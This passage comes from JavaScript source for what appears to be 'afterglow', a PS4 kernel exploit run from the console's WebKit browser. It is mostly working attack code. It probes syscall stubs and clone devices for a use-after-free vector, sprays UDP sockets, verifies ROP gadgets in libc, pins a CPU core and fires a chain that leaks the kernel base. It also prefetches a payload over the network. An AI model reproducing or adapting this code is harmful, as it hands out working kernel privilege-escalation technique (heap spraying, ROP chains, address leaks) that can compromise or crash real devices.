    while (j + 1 < nums.length && nums[j + 1] === nums[j] + 1) j++;
    parts.push(i === j ? String(nums[i]) : nums[i] + "-" + nums[j]);
    i = j + 1;
  }
  return parts.join(",");
}

function scanSonyStubs() {
  if (STATE.sonyStubs) return STATE.sonyStubs;
  const c = host();
  const found = {};
  const base = c.libkernelBase;
  if (base) {
    const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
    for (let o = 0; o < limit; o += 16) {
      const q = c.p.read8(base.add32(o));
      /* 48 c7 c0 <nr32>  49 89 ca  0f 05  -- the stub shape seedStubs uses */
      if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
      const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
      if (n >= 500 && n <= 700 && !found[n]) found[n] = base.add32(o);
    }
  }
  /* register them where sc() looks, so an opt-in probe can actually call one */
  for (const k in found) STATE.stubs[k] = found[k];
  STATE.sonyStubs = found;
  return found;
}

/* ------------------------------------- libkernel_web stub census (p12)

   The kernel checks, on every syscall entry (amd64_syscall @0xffffffffca6881c0),
   that tf_rip lies inside the process's registered syscall-stub text window
   (sce_param+0xe8 .. +0xf0) and that the bytes at tf_rip-11 are
   `c7 c0 <nr32> ... 89` with <nr32> equal to the number being requested.
   Otherwise it logs "The application directly issues a syscall instruction"
   and returns -2 or panics. So a syscall is reachable from WebKit if and only
   if a real stub for it exists inside libkernel_web -- the stub set is the
   boundary, enforced in ring 0, not a convention.

   scanSonyStubs() was only ever a 16-byte-step exact-match scan and reported
   nothing, which is not by itself proof of absence. This walks every byte,
   verifies the `49 89 ca 0f 05` tail too, and reports the whole set plus the
   offsets it found them at -- so "absent" becomes a measurement, not a guess.

   Zero risk: reads this process's own libkernel text, calls nothing. */

/* Where the stubs are, measured offline on ps4_sprx\libkernel.sprx (the full
   decrypted module): all 302 stubs sit in text offsets 0x479..0x2ba0, i.e. a
   compact table in the first 11 KB, and 297 of them on a 16-byte boundary.
   So the window seedStubs() already reads (0..k_scan_stage1 = 0x40000) covers
   the whole table with room to spare, and no ELF-header walk is needed --
   which is just as well, because this module's PT_LOAD puts text at vaddr 0,
   so base+0x20 is code, not e_phoff. */
function censusStubs() {
  if (STATE.census) return STATE.census;
  const c = host();
  const base = c.libkernelBase;
  const found = {}, hits = [];
  let stop = "";
  const lo = 0;
  const hi = (c.off && c.off.k_scan_stage1) || 0x40000;
  if (!base) { stop = "no base"; }
  else {
    for (let o = lo; o + 12 <= hi; o++) {
      let q1, q2;
      try { q1 = c.p.read8(base.add32(o)); }
      catch (e) { stop = "read fault at 0x" + o.toString(16); break; }
      if ((q1.low & 0x00ffffff) !== 0xc0c748 || (q1.hi >>> 24) !== 0x49) continue;
      try { q2 = c.p.read8(base.add32(o + 8)); } catch (e) { continue; }
      /* 49 89 ca 0f 05 -> b8=89 b9=ca b10=0f b11=05 */
      if ((q2.low & 0xffff) !== 0xca89 || (q2.low >>> 16) !== 0x050f) continue;
      const n = ((q1.low >>> 24) | ((q1.hi & 0x00ffffff) << 8)) >>> 0;
      hits.push([n, o]);
      if (found[n] === undefined) found[n] = o;
    }
  }
  const nums = Object.keys(found).map(Number).sort(function (a, b) { return a - b; });
  /* register them where sc() looks, so a probe can actually call one */
  for (let i = 0; i < nums.length; i++) STATE.stubs[nums[i]] = base.add32(found[nums[i]]);
  STATE.census = { found: found, nums: nums, hits: hits, lo: lo, hi: hi, stop: stop };
  return STATE.census;
}

function probeCensus() {
  const cen = censusStubs();
  const nums = cen.nums;
  if (!nums.length) {
    say("probe census   none in " + ((cen.hi - cen.lo) >>> 10) + "K"
        + " [0x" + cen.lo.toString(16) + "..0x" + cen.hi.toString(16) + "]"
        + (cen.stop ? " (" + cen.stop + ")" : ""));
    return;
  }
  const sony = nums.filter(function (n) { return n >= 500 && n <= 700; });
  const al = {}, aligns = [];
  for (let i = 0; i < cen.hits.length && i < 4000; i++) {
    const m = cen.hits[i][1] & 0xf;
    if (al[m] === undefined) { al[m] = 0; aligns.push(m); }
    al[m]++;
  }
  aligns.sort(function (a, b) { return a - b; });
  say("probe census   n=" + nums.length + " hits=" + cen.hits.length
      + " min=" + nums[0] + " max=" + nums[nums.length - 1]
      + " win=0x" + cen.lo.toString(16) + "..0x" + cen.hi.toString(16)
      + " (" + ((cen.hi - cen.lo) >>> 10) + "K)"
      + (cen.stop ? " (" + cen.stop + ")" : ""));
  say("probe census   align " + aligns.map(function (m) { return m + ":" + al[m]; }).join(" "));
  let omin = -1, omax = -1;
  for (let i = 0; i < cen.hits.length; i++) {
    const o = cen.hits[i][1];
    if (omin < 0 || o < omin) omin = o;
    if (o > omax) omax = o;
  }
  say("probe census   block 0x" + omin.toString(16) + "..0x" + omax.toString(16));
  const list = nums.length > 90 ? nums.slice(0, 90).join(",") + ",+" + (nums.length - 90) : nums.join(",");
  say("probe census   all " + list);
  say("probe census   sony " + (sony.length ? sony.join(",") : "none"));
  const need = Object.keys(S).map(function (k) { return S[k]; });
  const miss = need.filter(function (n) { return cen.found[n] === undefined; });
  say("probe census   S " + (need.length - miss.length) + "/" + need.length + " present"
      + (miss.length ? " missing " + miss.join(",") : ""));
  /* The decisive comparison against the full offline table (see SUPERSET).
     "absent" is every syscall this libkernel_web cannot reach; "extra" would
     be surface the offline table never had. Only meaningful on a full window. */
  if (cen.hi >= 0x2c00) {
    const gone = SUPERSET.filter(function (n) { return cen.found[n] === undefined; });
    say("probe census   absent " + (gone.length ? gone.join(",") : "none"));
    const extra = nums.filter(function (n) { return SUPERSET.indexOf(n) < 0; });
    if (extra.length) say("probe census   extra " + extra.join(","));
  }
}

function probeSyscalls() {
  const found = scanSonyStubs();
  const nums = [];
  for (const k in found) nums.push(+k);
  nums.sort(function (a, b) { return a - b; });
  say("probe sys    libkernel sony-stubs "
      + (nums.length ? nums.length + " [" + nums.join(",") + "]" : "none"));
  const have = [], lack = [];
  for (const k in SONY_NAMES) {
    (found[+k] ? have : lack).push(SONY_NAMES[k] + "=" + k);
  }
  say("probe sys    present " + (have.length ? have.join(" ") : "none"));
  say("probe sys    absent  " + (lack.length ? lack.join(" ") : "none"));
}

/* Opt-in only (&jitshm=1). This is the one thing in the probe that actually
   enters a Sony allocator, and a wrong argument could fault the kernel, so it
   is deliberately outside the default run. It creates a small JIT region,
   aliases it, maps it read-only, then drops everything again.

   p9: the real prototype, read straight out of kernel_1404.bin. sysent[533]
   (0xffffffffca78eed0) is reached through jitshm_rglist, and it reads its
   arguments from the uap at these offsets only:

       [uap+0x00]  never touched      -> the handler ignores argument 0
       [uap+0x08]  size  (64-bit)     -> test r13d,0x3fff : multiple of 0x4000
       [uap+0x10]  flags (32-bit)     -> test ecx,0xffffffc8 : subset of 0x37

       int jitshm_create(void *addr, uint64_t size, int flags);
       int jitshm_alias(int fd, int flags);      534, flags must be a subset

   So the size is argument *two*, not one. p8 called create(size, 0), which
   put the size into the ignored slot and left the real size at zero -- every
   answer it got back was about a zero-length region, which is why 14.04 told
   us nothing useful. p9 passes the three slots the handler actually reads.
   Flags stay 0: bits 2 and 4 of 0x37 select the wiring paths, and we do not
   need to enter those to learn whether the syscall is callable here. */
function probeJitshm() {
  const found = scanSonyStubs();
  if (!found[533]) { say("probe jitshm skipped: no stub for jitshm_create (533)"); return; }
  const CREATE = 533, ALIAS = 534;
  const size = 0x4000;               /* one 16 KiB page: smallest legal region */
  const fd = sc(CREATE, 0, size, 0).i32;   /* addr, size, flags */
  if (fd < 0) {
    const e = host().errno();
    say("probe jitshm create=e" + e + " (addr=0 size=" + size + " flags=0)"
        + (e === 1 ? " EPERM: privilege check refused"
          : e === 12 ? " ENOMEM"
          : e === 22 ? " EINVAL: size/flags rejected" : ""));
    return;
  }
  say("probe jitshm create=ok fd=" + fd + " size=" + size + " flags=0");
  if (found[ALIAS]) {
    const afd = sc(ALIAS, fd, 0).i32;
    say("probe jitshm alias=" + (afd >= 0 ? ("ok fd=" + afd) : ("e" + host().errno())));
    if (afd >= 0) sc(S.close, afd);
  } else say("probe jitshm alias=no-stub");
  const mr = sc(S.mmap, 0, 0x1000, 1, 0x1, fd, 0);
  /* mmap reports failure as a full 64-bit -1, so test both halves */
  const bad = (mr.lo >>> 0) === 0xffffffff && (mr.hi >>> 0) === 0xffffffff;
  const ok = !bad && !((mr.lo >>> 0) === 0 && (mr.hi >>> 0) === 0);
  say("probe jitshm mmap=" + (ok ? ("ok at " + text(v(mr.lo, mr.hi)))
                                : ("e" + host().errno())));
  if (ok) sc(S.mprotect, v(mr.lo, mr.hi), 0x1000, 7);
  sc(S.close, fd);
}

export function probeAfterglow(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, reasons: [] };
  const no = function (why) { out.reasons.push(why); };

  const noStub = seedStubs();
  out.stubs = noStub.length ? ("missing " + noStub.join(",")) : "all resolved";
  /* getdirentries is nice to have, not required: without it the probe still
     reports the device-open scan. So it must not count as a hard blocker. */
  const fatalStubs = noStub.filter(function (n) { return n !== S.getdirentries; });
  if (fatalStubs.length) no("no libkernel stub for syscall " + fatalStubs.join(","));

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) {
    const m = findLibByShape();
    if (m.base) { lib = { base: m.base, at: "gadget shape", count: lib.count, seen: lib.seen }; }
    else say("AG libc: " + m.note + " | entries=" + m.entries
             + " first=[" + m.first.join(" ") + "]");
  }
  const libc = lib.base;
  out.libc = libc ? (text(libc) + " via " + lib.at) : "not found";
  out.modules = lib.count;
  if (!libc) {
    no(lib.note || "libSceLibcInternal is not mapped");
    say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv
        + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
    return out;
  }

  let missing = null;
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    if (!sameBytes(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) { missing = name; break; }
  }
  out.gadgets = missing ? ("missing " + missing) : "all present";
  if (missing) no("gadget " + missing + " is missing -- different libc build");

  let dirty = 0;
  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
  }
  out.tail = (HOST.last - HOST.free) + " bytes, " + dirty + " dwords non zero";
  if (dirty) no("the spare room behind libc is occupied");

  let node = null;
  for (let i = 0; i < PROBE_NODES.length; i++) {
    const fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (fd >= 0) { node = PROBE_NODES[i]; break; }
  }
  out.probeNode = node;
  if (!node) no("no usable device node for the probe descriptor");

  /* Every candidate came back ENOENT (errno 2), not EACCES: the devfs ruleset
     hides them from this sandbox entirely, but /dev/rng still opens. So ask
     the sandbox what /dev actually holds rather than guessing names. Listing
     is best effort -- if getdirentries is missing or refused, the scan below
     still runs, it just has no map to go on. */
  out.devList = "unavailable";
  const devNames = [];
  if (stubFor(S.getdirentries)) {
    const dirFd = sc(S.open, cstr("/dev").at, 0).i32;
    if (dirFd >= 0) {
      const buf = alloc(0x2000), base = alloc(8), names = [];
      let rv = 0;
      /* The PS4 kernel is FreeBSD 9 based, where struct dirent is
           u32 d_fileno @0, u16 d_reclen @4, u8 d_type @6, u8 d_namlen @7,
           char d_name[] @8
         (not the FreeBSD 12+ layout with d_off and a u16 namlen). The first
         record decides: a sane reclen at +4 means the 9 layout, otherwise
         fall back to the newer one so an unexpected kernel still lists. */
      let layout = 0;
      for (let guard = 0; guard < 16; guard++) {
        rv = sc(S.getdirentries, dirFd, buf.at, 0x2000, base.at).i32;
        if (rv <= 0) break;
        if (!layout) {
          const r4 = buf.dv.getUint16(4, true), r16 = buf.dv.getUint16(16, true);
          layout = (r4 >= 8 && r4 <= rv) ? 9 : ((r16 >= 20 && r16 <= rv) ? 12 : 9);
        }
        const rcOff = layout === 9 ? 4 : 16;
        const nlOff = layout === 9 ? 7 : 19;
        const nmOff = layout === 9 ? 8 : 20;
        let p = 0, got = 0;
        while (p + nmOff < rv) {
          const reclen = buf.dv.getUint16(p + rcOff, true);
          if (reclen < nmOff || p + reclen > rv) break;
          const namlen = layout === 9 ? buf.u8[p + nlOff]
                                      : (buf.u8[p + nlOff] | (buf.u8[p + nlOff + 1] << 8));
          let s = "", max = namlen > 0 && namlen < 256 ? namlen : 0;
          if (!max) { /* namlen field not where we thought: copy until NUL */
            let q = p + nmOff;
            while (q < p + reclen && buf.u8[q] && s.length < 255) s += String.fromCharCode(buf.u8[q++]);
          } else {
            for (let q = 0; q < max; q++) s += String.fromCharCode(buf.u8[p + nmOff + q]);
          }
          if (s && s !== "." && s !== "..") { names.push(s); got++; }
          p += reclen;
        }
        if (!got) break;
      }
      sc(S.close, dirFd);
      for (let i = 0; i < names.length; i++) devNames.push(names[i]);
      out.devList = names.length ? names.join(" ") : "(empty or unparsed, rv=" + rv + ")";
    } else out.devList = "open /dev refused, errno " + host().errno();
  } else out.devList = "no getdirentries stub";

  /* A cloning node makes a new numbered unit on each open, and the unit lives
     only while the descriptor is held. So they are not a resource the sandbox
     hands out -- we make them. Held open on purpose here; closing one is what
     frees its clone, and that is the free the exploit needs, not something to
     do while counting.

     /dev/apm was afterglow's vector on 14.02, but Sony removed apm_clone in
     14.04 (7 -> 6 clone handlers in the cdevsw table). The same UAF shape
     works on any clone-capable cdev, so probe every candidate that still
     exists and report which ones actually clone. */
  const CLONE_CANDIDATES = [
    "/dev/apm", "/dev/dsp", "/dev/mixer", "/dev/fuse", "/dev/ctty",
    "/dev/audit_pipe", "/dev/pcm", "/dev/nvram", "/dev/klog", "/dev/console",
    "/dev/tty", "/dev/ptmx", "/dev/bpf", "/dev/random", "/dev/urandom",
    "/dev/rng", "/dev/null", "/dev/zero", "/dev/mem", "/dev/tap",
  ];
  /* Anything the listing actually found gets tested too, so a clone node with
     an unexpected name is not missed just because it was not on the guess
     list. Dedupe against the static list. */
  const seen = {};
  for (let i = 0; i < CLONE_CANDIDATES.length; i++) seen[CLONE_CANDIDATES[i]] = true;
  for (let i = 0; i < devNames.length; i++) {
    const dev = "/dev/" + devNames[i];
    if (!seen[dev]) { seen[dev] = true; CLONE_CANDIDATES.push(dev); }
  }
  out.devices = {};
  let best = null;
  /* dmem0 and dce are memory-ish devices: a read on them is the most likely
     thing in this probe to misbehave, so they are tested last and everything
     else is already on screen if one of them wedges. */
  const RISKY = { "/dev/dmem0": 1, "/dev/dce": 1 };
  const readOrder = [];
  for (let c = 0; c < CLONE_CANDIDATES.length; c++) {
    const dev = CLONE_CANDIDATES[c];
    const held = [];
    for (let i = 0; i < 20; i++) {
      const fd = sc(S.open, cstr(dev).at, 0).i32;
      if (fd < 0) break;
      held.push(fd);
    }
    const baseErr = held.length ? 0 : host().errno();
    const open = [], refused = [];
    for (let u = 0; u < 32; u++) {
      const fd = sc(S.open, cstr(dev + u).at, 0).i32;
      if (fd >= 0) { open.push(u); sc(S.close, fd); }
      else if (refused.length < 3) refused.push(u + ":e" + host().errno());
    }
    out.devices[dev] = {
      clones: held.length, baseErr: baseErr,
      units: open.length, unitList: open.length ? open.join(",") : "none",
    };
    for (let i = 0; i < held.length; i++) sc(S.close, held[i]);
    /* Report only the interesting ones: a node that would not open (ENOENT,
       the common case here) is noise in a 20-entry list. */
    const note = held.length > 0
      ? "clones=" + held.length + " units=" + open.length + " [" + (out.devices[dev].unitList) + "]"
      : (baseErr === 2 ? null : "open errno=" + baseErr);
    if (note) say("probe dev    " + dev + " " + note);
    /* the vector we want: base opens AND numbered units appear per-open */
    if (held.length > 0 && open.length >= 3 && (!best || open.length > best.units)) {
      best = { dev: dev, clones: held.length, units: open.length,
               unitList: out.devices[dev].unitList };
    }
  }
  /* No clone device survived, so the UAF shape has no home here. Before
     calling the device route dead, ask each node that DID open what it can do:
     a memory-ish node (/dev/dmem0?) that answers lseek with a real size, or
     accepts mmap PROT_READ|WRITE, is a different and possibly better bug
     surface than a clone UAF. Best effort -- a failure here is just a "-". */
  out.caps = {};
  for (const dev in out.devices) {
    if (!out.devices[dev].clones) continue;
    /* Open O_RDWR first so a writable mapping is not refused merely because
       the fd was read-only (that EACCES is an fd-mode artifact, not a device
       refusal). Fall back to O_RDONLY for nodes that only allow reading. */
    let fd = sc(S.open, cstr(dev).at, 2).i32;
    let mode = "rw";
    if (fd < 0) { fd = sc(S.open, cstr(dev).at, 0).i32; mode = "ro"; }
    if (fd < 0) {
      out.caps[dev] = "open refused e" + host().errno();
      say("probe cap    " + dev + " " + out.caps[dev]);
      continue;
    }
    const size = sc(S.lseek, fd, 0, 2).i32;          /* SEEK_END -> size */
    const zero = sc(S.lseek, fd, 0, 0).i32;          /* back to SEEK_SET */
    /* read-only mapping isolates "device refuses mmap" from "fd not writable" */
    const mr = sc(S.mmap, 0, 0x1000, 1, 0x1, fd, 0);  /* PROT_READ, MAP_SHARED */
    const mrOk = mr.i32 !== -1 && mr.i32 !== 0;
    const mrErr = mrOk ? 0 : host().errno();
    if (mrOk) sc(S.mprotect, v(mr.lo, mr.hi), 0x1000, 7);
    let rwStr = "-", mw = null, mwOk = false;
    if (mode === "rw") {
      mw = sc(S.mmap, 0, 0x1000, 3, 0x1, fd, 0); /* PROT_READ|WRITE */
      mwOk = mw.i32 !== -1 && mw.i32 !== 0;
      const mwErr = mwOk ? 0 : host().errno();
      if (mwOk) sc(S.mprotect, v(mw.lo, mw.hi), 0x1000, 7);
      rwStr = mwOk ? "ok" : "e" + mwErr;
    }
    out.caps[dev] = "size=" + size + (zero === 0 ? "" : "(seek-fail)")
      + " open=" + mode
      + " rd=" + (mrOk ? "ok" : "e" + mrErr)
      + " rw=" + rwStr;
    say("probe cap    " + dev + " " + out.caps[dev]);
    /* cap only says a map was accepted; ask what the node actually is while
       the descriptor is still open. A throw here must not lose the cap line,
       so it is contained. */
    try { probeNodeDeep(dev, fd, mode, size, mr, mrOk, mw, mwOk); }
    catch (e) { say("probe mem    " + dev + " threw " + (e && e.message)); }
    sc(S.close, fd);
    readOrder.push(dev);
  }

  /* mmap said no to everything, but the descriptor may still serve reads.
     Safe nodes first, memory-ish ones last. */
  for (let pass = 0; pass < 2; pass++) {
    for (let i = 0; i < readOrder.length; i++) {
      const d = readOrder[i];
      if (!!RISKY[d] !== (pass === 1)) continue;
      try { probeReadPath(d); }
      catch (e) { say("probe rd     " + d + " threw " + (e && e.message)); }
    }
  }

  /* The nodes whose cap errno was EPERM (e1) or EACCES (e13) have an mmap
     method that refused them. Ask the same question again in other shapes
     before treating that as final: EINVAL (e22) nodes have no method at all
     and are skipped. */
  for (let i = 0; i < readOrder.length; i++) {
    const d = readOrder[i];
    const c = out.caps[d] || "";
    if (!/rd=e(1|13)\b/.test(c) && !/rw=e(1|13)\b/.test(c)) continue;
    try { probeMmapMatrix(d); }
    catch (e) { say("probe mmap   " + d + " threw " + (e && e.message)); }
  }

  /* The two memory nodes, and an errno census of the rest of the short list.
     dmem last: a read on it is the likeliest thing here to misbehave, and
     everything above is already on screen if it does. */
  try { probeOpenErrs(); }
  catch (e) { say("probe open   threw " + (e && e.message)); }
  try { probeDmemMap("/dev/dce"); }
  catch (e) { say("probe dmem   threw " + (e && e.message)); }
  try { probeDmemMap("/dev/dmem0"); }
  catch (e) { say("probe dmem   threw " + (e && e.message)); }
  try { probeOpenCandidates(); }
  catch (e) { say("probe openx  threw " + (e && e.message)); }
  try { probeGlycerin(); }
  catch (e) { say("probe glyc   threw " + (e && e.message)); }
  try { probeDceIoctl(); }
  catch (e) { say("probe dioctl threw " + (e && e.message)); }
  try { probeDceCtx(); }
  catch (e) { say("probe dcectx threw " + (e && e.message)); }
  try { probeFlipCensus(); }
  catch (e) { say("probe flip   threw " + (e && e.message)); }
  try { probeDmemIoctl(); }
  catch (e) { say("probe dmioctl threw " + (e && e.message)); }
  try { probeDmemMapCmd(); }
  catch (e) { say("probe dmemmap threw " + (e && e.message)); }
  try { probeCensus(); }
  catch (e) { say("probe census   threw " + (e && e.message)); }
  try { probeUngated(); }
  catch (e) { say("probe ungat  threw " + (e && e.message)); }

  /* Which Sony syscalls this libkernel exposes at all -- zero risk, always
     run. Then, only if asked, actually enter the jitshm allocator. */
  try { probeSyscalls(); }
  catch (e) { say("probe sys    threw " + (e && e.message)); }
  try {
    if (host().params && host().params.get("jitshm") === "1") probeJitshm();
  } catch (e) { say("probe jitshm threw " + (e && e.message)); }

  out.cloneDev = best ? best.dev : null;
  out.apm = (out.devices["/dev/apm"].clones
    ? (out.devices["/dev/apm"].clones + " clones held")
    : ("refused, errno " + out.devices["/dev/apm"].baseErr));
  out.units = best ? best.units : 0;
  out.unitList = best ? best.unitList : "none";
  out.unitRefused = "-";
  out.vector = best ? (best.dev + " clones, " + best.units + " units") : "none";
  if (!best) no("no clone device opens with per-open numbered units");

  const pin = pinCore();
  out.pin = pin.ok ? ("core " + pin.core + " of [" + pin.allowed + "]") : ("FAILED: " + pin.note);
  if (!pin.ok) no("cannot pin to a cpu: " + pin.note);

  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.udp = socks.length;

  /* How wide the window would be. Setting the option allocates in the zone
     the exploit uses, but nothing was freed here, so there is no hole to
     win -- the sockets are closed again right after. */
  if (socks.length) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    pokeAt(req, 8, alloc(16).at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    /* Measure it the way the real run does it: batched and prebuilt.
       Unbatched, the probe reported 16 ms where the run sits under one -- a
       number pointing the wrong way is worse than no number. */
    const stub = stubFor(S.setsockopt);
    const nb = (host().prepareMany && host().runPrepared && stub) ? (STATE.batch || TUNE.batch) : 0;
    let t0, t1;
    if (nb) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      const fertig = [];
      for (let i = 0; i < calls.length; i += nb) {
        try { fertig.push(host().prepareMany(calls.slice(i, i + nb))); }
        catch (e) { fertig.length = 0; break; }
      }
      if (fertig.length) {
        host().runPrepared(fertig[0]);                       /* aufwaermen */
        t0 = performance.now();
        for (let i = 0; i < fertig.length; i++) host().runPrepared(fertig[i]);
        t1 = performance.now();
        out.window = (t1 - t0).toFixed(2) + " ms in " + fertig.length + " entries";
      }
    }
    if (out.window === undefined) {
      t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
    }
  } else out.window = "not measured";

  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
  if (socks.length < TUNE.sprays) {
    no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
  }

  out.ok = out.reasons.length === 0;
  /* one item per line: the console log pane cuts at the right edge, and the
     number this whole exercise is about was the one falling off it */
  say("probe /dev   " + out.devList);
  say("probe libc   " + out.libc);
  say("probe gadget " + out.gadgets + ", tail " + out.tail);
  say("probe vector " + out.vector + " (run needs >=3 units)");
  say("probe pin    " + out.pin);
  say("probe window " + out.window);
  say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
  if (out.ok) say("probe VERDICT usable");
  else for (let i = 0; i < out.reasons.length; i++) say("probe BLOCKED " + out.reasons[i]);
  return out;
}

/* --------------------------------------------------------------- the run */

async function attempt(ctx, opts) {
  STATE.ctx = ctx;
  opts = opts || {};
  STATE.retry = false;
  say("afterglow -- ps4 kernel exploit, firmware 14.00 / 14.02 (raw13 host)");

  const missing = seedStubs();
  if (missing.length) {
    say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
    return false;
  }

  /* pre-fetch the payload while HTTP is still alive -- kernel patches kill
     the browser's network stack, so any fetch after that point freezes the
     console forever.  Stash the bytes now; loadEnabler / loadPayload will
     use this blob instead of hitting the dead network post-patch. */
  let prefetchedPayload = null;
  {
    const pfWant = (ctx.params && ctx.params.get("payload"));
    if (pfWant) {
      say("[pre] fetching " + pfWant + " (XHR, 4s timeout)");
      try {
        var xhr = new XMLHttpRequest();
        xhr.open("GET", pfWant + (pfWant.indexOf("?") < 0 ? "?" : "&") + "_=" + Date.now(), false);
        /* PS4 WebKit does not support responseType="arraybuffer" on synchronous
           XHR -- it throws "The object does not support the operation or argument".
           Use binary string mode instead and decode with charCodeAt. */
        xhr.overrideMimeType("text/plain; charset=x-user-defined");
        try { xhr.timeout = 4000; } catch (_) {} /* PS4 also throws on .timeout for sync XHR */
        xhr.send();
        if (xhr.status >= 200 && xhr.status < 300 && xhr.responseText) {
          const s = xhr.responseText;
          prefetchedPayload = new Uint8Array(s.length);
          for (let i = 0; i < s.length; i++) prefetchedPayload[i] = s.charCodeAt(i) & 0xff;
        }
      } catch (e) {
        say("[pre] XHR failed: " + (e && e.message));
      }
      if (prefetchedPayload) say("[pre] " + prefetchedPayload.length + " bytes stashed");
      else say("[pre] HTTP miss -- will try USB post-patch");
    }
  }

  /* the free and the refill have to happen on one core, or they land in
     different per cpu buckets and the hole is never refilled */
  const pin = pinCore();
  if (!pin.ok) {
    say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
    say("  Unpinned, the free and the refill land in different per cpu buckets,");
    say("  the hole is filled by somebody else, and ring 0 continues on that");
    say("  stranger's stack pointer. That is a dead console, not a bad run.");
    return false;
  }
  say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");

  /* Is the kernel already open? A reload on a console that has been done once
     would otherwise burn triggers against a kernel that is already patched --
     and the enabler restarting SceShellUI is exactly what makes the browser
     reload. rwx mmap is the cheapest question that only answers yes after a
     successful run. */
  {
    const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
    if (m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 0x4000, 7).i32 === 0) {
      say("  this kernel is already open -- a run has succeeded on this boot.");
      say("  Not firing again; reboot the console for a fresh one.");
      return false;
    }
  }

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) lib = findLibByShape();
  const libc = lib.base;
  if (!libc) { say("  " + (lib.note || "libc is not mapped")); return false; }

  const gad = {};
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    const at = plus(libc, GADGETS[name][0]);
    if (!sameBytes(rdbuf(at, want.length), want)) {
      say("  gadget " + name + " is missing -- this is not the libc build we know");
      return false;
    }
    gad[name] = at;
  }

  const shot = shooter(gad);
  const hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);

  /* ---- the kernel base ------------------------------------------------- */

  let kbase = STATE.base;
  if (kbase) {
    say("[1] base " + text(kbase) + ", carried over from this boot");
  } else {
    const win = alloc(TUNE.window + 16);
    wipe(win, TUNE.window + 16);

    say("[1] firing first take ...");
    const r = shot.take(function (c) {
      /* round down to the start of the slab, so the window also covers the
         neighbours that sit below the freed object */
      c.gad("rcx"); c.num(14); c.gad("shr"); c.gad("shl");
      c.grab(win.at, TUNE.window);
    });
    say("[1] take returned " + r + ", scanning " + TUNE.window + " bytes");

    const at = function (off) { return qAt(win, off); };

    /* four kernel pointers spaced 0x20/0x40/0x50 apart identify the object */
    let found = null;
    for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
      const a = at(off);
      if (a.hi === 0xffffffff) {
        const b = at(off + 8), c2 = at(off + 0x10), d = at(off + 0x18);
        if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff
            && ((b.low - a.low) >>> 0) === 0x20
            && ((c2.low - a.low) >>> 0) === 0x40
            && ((d.low - a.low) >>> 0) === 0x50) { found = a; break; }
      }
    }

    /* One pointer is enough on its own: the base sits on a 16 KiB grid, so
       the anchor can only ever show up at a single offset within a page. This
       runs even when the signature matched, because two methods that agree
       are worth more than one that cannot be checked -- and a wrong base
       sends the next chain straight through a nonsense descriptor table,
       which is the likeliest way this step takes the console with it. */
    let voted = null;
    {
      const mark = K.anchor % 0x4000, tally = {};
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = at(off);
        if (a.hi === 0xffffffff && a.low !== 0xffffffff && a.low % 0x4000 === mark) {
          const b = (a.low - K.anchor) >>> 0;
          if (b % 0x4000 === 0) tally[b] = (tally[b] || 0) + 1;
        }
      }
      let best = null, top = 0, second = 0;
      for (const b in tally) {
        const n = tally[b];
        if (n > top) { second = top; best = Number(b); top = n; }
        else if (n > second) second = n;
      }
      if (best !== null && top > second) voted = v(best + K.anchor, 0xffffffff);
    }

    if (found && voted && !same(found, voted)) {
      say("[1] the two readings disagree: " + text(found) + " against " + text(voted)
          + " -- stopping here");
      return false;
    }
    found = found || voted;
    if (found && ((found.low - K.anchor) >>> 0) % 0x4000 !== 0) {
      const rem = ((found.low - K.anchor) >>> 0) % 0x4000;
      const delta = rem <= 0x2000 ? rem : -(0x4000 - rem);
      const oldA = K.anchor;
      K.anchor += delta;
      say("[1] anchor grid-shifted " + delta + ": 0x" + oldA.toString(16) + " -> 0x" + K.anchor.toString(16));
    }

    say("[1] leak: queue=" + r + " sprays=" + shot.sprayed + " anchor="
        + (found ? text(found) : "missed")
        + ((found && voted && same(found, voted)) ? " (both readings agree)" : ""));
    if (!found) {
      if (r === null && shot.sprayed === 0) {
        say("    no free apm unit left -- this boot is spent, reboot the console.");
      } else {
        say("    the spray did not take");
        STATE.retry = true;
      }
      return false;
    }
    kbase = plus(found, -K.anchor);
    STATE.base = kbase;
    say("    base " + text(kbase));
  }

  /* ---- scan for shifted kernel gadgets (14.02 auto-resolve) ----------- */
  {
